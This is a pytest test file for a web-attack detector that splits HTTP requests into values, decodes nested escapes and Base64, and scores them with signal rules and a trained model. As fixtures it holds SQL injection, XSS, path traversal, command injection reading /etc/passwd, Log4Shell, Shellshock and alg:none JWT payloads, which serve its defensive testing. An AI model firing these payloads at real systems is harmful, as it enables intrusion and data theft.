"""Splitting a request into values, their signals, and the model on them (ARCHITECTURE §17.13)."""

from __future__ import annotations

import base64
import hashlib
import json
import time
from datetime import UTC, datetime
from pathlib import Path
from urllib.parse import quote

import pytest
from hypothesis import given
from hypothesis import strategies as st

from warden.models.events import FieldValue, NormalizedEvent, Tier
from warden.models.web_request import RequestValue, WebRequest
from warden.paths import get_paths
from warden.web import value_model as vm
from warden.web.signals import FAMILIES, TRANSFORMS, SignalSet, load_signals
from warden.web.values import MAX_TEXT, MAX_VALUES, decoded, request_of, request_values, shorten


@pytest.fixture(scope="module")
def signals() -> SignalSet:
    return load_signals(get_paths().config / "web_signals.json")


def _texts(request: WebRequest, place: str = "argument") -> list[tuple[str, str]]:
    return [(v.name, v.text) for v in request_values(request) if v.place == place]


def test_query_form_json_and_multipart_give_the_same_kind_of_values() -> None:
    form = WebRequest(method="POST", url="/a", body="user=bob&pass=x%27")
    body = json.dumps({"user": "bob", "deep": [{"pass": "x'"}, 5, None]})
    parts = (
        '--b\r\nContent-Disposition: form-data; name="user"\r\n\r\nbob\r\n'
        '--b\r\nContent-Disposition: form-data; name="f"; filename="s.php"\r\n\r\n<?php\r\n--b--'
    )
    assert _texts(WebRequest(method="GET", url="/a?user=bob&flag")) == [
        ("user", "bob"),
        ("", "flag"),
    ]
    assert _texts(form) == [("user", "bob"), ("pass", "x%27")]
    assert _texts(WebRequest(method="POST", url="/a", body=body)) == [
        ("user", "bob"),
        ("pass", "x'"),
    ]
    found = _texts(WebRequest(method="POST", url="/a", body=parts))
    assert ("user", "bob") in found
    assert ("f", "<?php") in found
    assert ("field or file name", "s.php") in found


def test_readable_text_inside_base64_is_a_value_too() -> None:
    once = base64.b64encode(b"; cat /etc/hosts && id #").decode()
    twice = base64.b64encode(once.encode()).decode()
    for wrapped in (once, twice, twice.rstrip("="), quote(twice)):
        found = _texts(WebRequest(method="GET", url=f"/a?c={wrapped}"))
        assert ("c", wrapped) in found
        assert ("c (Base64)", "; cat /etc/hosts && id #") in found
    plus = base64.b64encode(b"<?xml ~~~ >>> system('id') ?>").decode()
    assert "+" in plus
    assert any("system" in t for _, t in _texts(WebRequest(method="GET", url=f"/a?c={plus}")))
    token = ".".join(
        base64.urlsafe_b64encode(part).decode().rstrip("=")
        for part in (b'{"alg":"none","typ":"JWT"}', b'{"sub":"1","admin":true}')
    )
    texts = [
        t
        for _, t in _texts(WebRequest(method="GET", url="/", headers=(("Auth", token),)), "header")
    ]
    assert '{"alg":"none","typ":"JWT"}' in texts


def test_ids_and_random_strings_are_not_taken_for_base64() -> None:
    for plain in ("479e5c321685f6e20cbbf93c38ae334c", "summer-collection-2024-shoes", "x" * 40):
        assert _texts(WebRequest(method="GET", url=f"/a?c={plain}")) == [("c", plain)]


def test_unparsed_bodies_are_kept_whole() -> None:
    for body in ("<a>x</a>", "{broken json", "\x00\x01binary"):
        assert _texts(WebRequest(method="POST", url="/a", body=body)) == [("body", body)]


def test_a_payload_in_a_broken_form_is_not_lost() -> None:
    for part in (
        'Content-Disposition: form-data; name="id"\n%{(#a=1)}',  # no empty line
        'Content-Disposition: form-data; name="f"; filename="%{(#a="x").(#b)}"\n\nx',
        'Content-Disposition: form-data; name="id" %{(#a=1)}',
    ):
        found = _texts(WebRequest(method="POST", url="/", body=f"--b\n{part}\n--b--"))
        assert any("#a=" in text for _, text in found), part
    plain = (
        'Content-Disposition: form-data; name="f"; filename="a.png"\nContent-Type: image/png\n\nx'
    )
    found = _texts(WebRequest(method="POST", url="/", body=f"--b\n{plain}\n--b--"))
    assert "part header" not in dict(found)


def test_headers_that_every_client_sends_are_left_out() -> None:
    request = WebRequest(
        method="GET",
        url="/",
        headers=(("Host", "h"), ("Accept", "*/*"), ("Cookie", "a=1; b=2"), ("X-Api", "() { :;}")),
    )
    assert _texts(request, "header") == [("X-Api", "() { :;}")]
    assert _texts(request, "cookie") == [("a", "1"), ("b", "2")]


@pytest.mark.parametrize(
    ("text", "plain"),
    [
        ("%2527", "'"),
        ("a+b", "a b"),
        ("&lt;script&gt;", "<script>"),
        (r"\u003cscript\x3e", "<script>"),
        ("%u0027", "'"),
        ("100%", "100%"),
    ],
)
def test_decoding_removes_nested_escapes(text: str, plain: str) -> None:
    assert decoded(text) == plain


@given(st.text(max_size=200), st.text(max_size=200), st.text(max_size=200))
def test_any_request_can_be_split_and_scored(url: str, name: str, body: str) -> None:
    request = WebRequest(method="GET", url=url, headers=((name, body),), body=body)
    values = request_values(request)
    assert values[0].place == "path"
    for value in values:
        value.text.encode("utf-8")
        assert len(value.text) <= MAX_TEXT + 1
        load = decoded(value.text)
        load.encode("utf-8")


def test_a_request_cannot_make_the_split_grow_without_bound() -> None:
    many = "&".join(f"a{i}=b{i}" for i in range(50_000))
    deep = "[" * 100_000 + "]" * 100_000
    nested = "[" * 200 + '"x"' + "]" * 200
    started = time.perf_counter()
    assert len(request_values(WebRequest(method="GET", url="/?" + many))) == MAX_VALUES
    assert request_values(WebRequest(method="POST", url="/", body=deep))
    assert request_values(WebRequest(method="POST", url="/", body=nested))
    assert time.perf_counter() - started < 5


def test_shortening_keeps_both_ends() -> None:
    text = "start" + "x" * 10_000 + "end"
    assert shorten(text).startswith("start")
    assert shorten(text).endswith("end")


def test_a_lone_surrogate_in_json_does_not_stop_the_scan(signals: SignalSet) -> None:
    [value] = [
        v
        for v in request_values(WebRequest(method="POST", url="/", body='{"a": "\\ud8cf"}'))
        if v.place == "argument"
    ]
    assert signals.features(value.place, value.text)


def test_the_pattern_file_is_complete(signals: SignalSet) -> None:
    assert len(signals.rules) > 150
    assert {rule.family for rule in signals.rules} <= set(FAMILIES)
    assert all(name in TRANSFORMS for rule in signals.rules for name in rule.transforms)
    assert len({rule.rule_id for rule in signals.rules}) == len(signals.rules)


@pytest.mark.parametrize(
    ("place", "text", "family"),
    [
        ("argument", "1' union select 1,2 from users--", "942"),
        ("argument", "<script>alert(1)</script>", "941"),
        ("argument", "../../../../etc/passwd", "930"),
        ("argument", ";cat /etc/passwd", "932"),
        ("header", "${jndi:ldap://x/a}", "944"),
    ],
)
def test_known_attacks_give_their_signal(
    signals: SignalSet, place: str, text: str, family: str
) -> None:
    assert family in {rule.family for rule in signals.matches(place, text)}  # type: ignore[arg-type]


def test_a_hostile_value_is_scanned_quickly(signals: SignalSet) -> None:
    for text in ("a" * MAX_TEXT, "' or " * 400, "<a " * 660, "(" * MAX_TEXT, "a=" * 1000):
        started = time.perf_counter()
        signals.features("argument", text)
        assert time.perf_counter() - started < 3


def _rows() -> list[vm.TrainingRequest]:
    rows = []
    for i in range(120):
        for source in ("one", "two"):
            url = f"/{source}/item?id={i}&name=user{i % 7}&note=hello+there"
            rows.append(vm.TrainingRequest(WebRequest(method="GET", url=url), False, source, "a"))
            bad = f"/{source}/item?id={i}'+or+{i}={i}--&name=user{i % 7}&note=hello+there"
            rows.append(vm.TrainingRequest(WebRequest(method="GET", url=bad), True, source, "b"))
    return rows


@pytest.fixture(scope="module")
def prepared(signals: SignalSet) -> vm.Prepared:
    return vm.prepare(signals, _rows())


def test_the_model_finds_the_value_that_makes_an_attack(
    signals: SignalSet, prepared: vm.Prepared
) -> None:
    model = vm.fit(prepared)
    attack = WebRequest(method="GET", url="/new?q=ordinary&z=7'+or+7=7--")
    harmless = WebRequest(method="GET", url="/new?q=ordinary&z=7")
    assert model.score(signals, attack).score > 0 > model.score(signals, harmless).score
    assert model.score(signals, attack).place == "argument"


def test_a_source_left_out_changes_the_model_and_its_scores_come_from_the_table(
    signals: SignalSet, prepared: vm.Prepared
) -> None:
    model = vm.fit(prepared, without="two")
    assert model.version != vm.fit(prepared).version
    scores = vm.row_scores(model, prepared, "two")
    assert set(scores) == {i for i, row in enumerate(prepared.rows) if row.source == "two"}
    first = min(scores)
    direct = model.score(signals, prepared.rows[first].request).score
    assert scores[first] == pytest.approx(direct, abs=1e-4)


def test_training_needs_both_labels(signals: SignalSet) -> None:
    rows = [row for row in _rows() if not row.attack]
    with pytest.raises(vm.ValueModelError):
        vm.fit(vm.prepare(signals, rows))


def test_a_changed_model_file_is_not_loaded(prepared: vm.Prepared, tmp_path: Path) -> None:
    path = vm.save(vm.fit(prepared), tmp_path)
    assert vm.load(tmp_path).version == vm.fit(prepared).version
    path.write_bytes(path.read_bytes() + b"x")
    with pytest.raises(vm.ValueModelError):
        vm.load(tmp_path)
    with pytest.raises(vm.ValueModelError):
        vm.load(tmp_path / "missing")


def test_an_event_gives_its_request() -> None:
    def event(**fields: str) -> NormalizedEvent:
        return NormalizedEvent(
            event_id="json:1",
            source="json",
            source_file="f",
            source_sha256="0" * 64,
            raw=b"x",
            raw_sha256=hashlib.sha256(b"x").hexdigest(),
            ts=datetime(2026, 1, 1, tzinfo=UTC),
            host="h",
            fields={
                name.replace("_", "-"): FieldValue(
                    handle=f"$F{n}", path=name.replace("_", "-"), value=value, tier=Tier.T2
                )
                for n, (name, value) in enumerate(fields.items(), 1)
            },
        )

    found = request_of(
        event(cs_method="GET", cs_uri_stem="/a", cs_uri_query="b=1", cs_user_agent="curl")
    )
    assert found == WebRequest(method="GET", url="/a?b=1", headers=(("User-Agent", "curl"),))
    assert request_of(event(cs_uri_stem="/a")) is None
    assert RequestValue(place="path", text="/a") in request_values(found)
